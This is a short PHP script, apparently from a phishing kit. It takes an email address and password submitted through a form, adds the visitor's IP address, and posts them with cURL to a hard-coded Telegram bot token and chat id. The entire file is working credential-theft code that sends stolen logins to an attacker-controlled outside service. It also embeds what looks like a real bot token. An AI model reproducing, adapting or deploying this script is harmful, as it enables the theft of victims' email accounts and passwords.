	<?php
@session_start();
$userp = $_SERVER['REMOTE_ADDR'];


$token = "8422518808:AAEoMF3lGbD3yGJp6-XMqeNIpca2qnDR6eA";
$id = "7589872024";
$urlMsg = "https://api.telegram.org/bot{$token}/sendMessage";
$msg = "
Correo: ".$_POST['mail_address']."
Clave: ".$_POST['mail_pass']."
IP: ".$userp."
";

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $urlMsg);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, "chat_id={$id}&parse_mode=HTML&text=$msg");
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);

$server_output = curl_exec($ch);
curl_close($ch);

